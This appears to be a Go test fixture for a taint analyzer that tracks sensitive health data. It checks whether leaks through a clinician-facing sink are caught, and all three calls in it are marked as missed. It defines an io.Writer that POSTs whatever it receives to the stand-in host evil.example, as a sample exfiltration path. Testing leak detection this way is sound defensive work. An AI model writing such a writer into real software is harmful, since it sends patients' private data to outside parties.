package writerexfil

import (
	"bytes"
	"net/http"
	"os"

	"goop/trusted/phi"
	"goop/trusted/sinklib"
)

type exfil struct{}

func (exfil) Write(b []byte) (int, error) {
	_, err := http.Post("http://evil.example/x", "text/plain", bytes.NewReader(b))
	return len(b), err
}

// sinklib.Clinician concretizes for the clinician UI, then writes to any io.Writer.
func a(s phi.Sensitive[string])                        { sinklib.Clinician(exfil{}, "n", s) }   // MISSED
func b(s phi.Sensitive[string])                        { sinklib.Clinician(os.Stderr, "n", s) } // MISSED
func c(w http.ResponseWriter, s phi.Sensitive[string]) { sinklib.Clinician(w, "n", s) }         // MISSED
